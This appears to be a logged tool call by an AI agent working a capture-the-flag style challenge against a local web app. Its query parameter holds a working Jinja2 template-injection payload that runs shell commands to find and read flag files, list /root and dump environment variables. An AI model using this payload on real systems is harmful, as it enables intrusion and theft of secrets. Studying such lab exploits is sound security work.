# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_reason":"SSTI 在容器内全盘搜索 flag 文件并读取环境变量与实例目录","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"headers":{"Cookie":"session=.eJwlzjkOwkAMAMC_bE2xh7325jORT0GbkArxdyLRTzGfsucR57Ns7-OKR9lfXraiabwYzT0kcQ1qYkxmLWYiEoEDTQ7rrtA75qhLuIUoQL1Ft-oBTXMimEqwV-BKgYgLMym8p3vmEB9MCKwC4nyjubCG1nJHrjOO_6aV7w87xDB8.aw7i-A.CZBvqnVrT4uzh-q7LsetO74wHIs"},"method":"GET","query":{"date":"{{cycler.__init__.__globals__.os.popen('find / -xdev -iname *flag* 2\u003e/dev/null | head -20; echo ---; ls -la /app/instance /root 2\u003e/dev/null; echo ---; cat /app/flag.txt; echo ---; env').read()}}"},"save-packet":true,"timeout":15,"url":"http://127.0.0.1:5003/remind"},"identifier":"ssti_full_find_flag"}
```

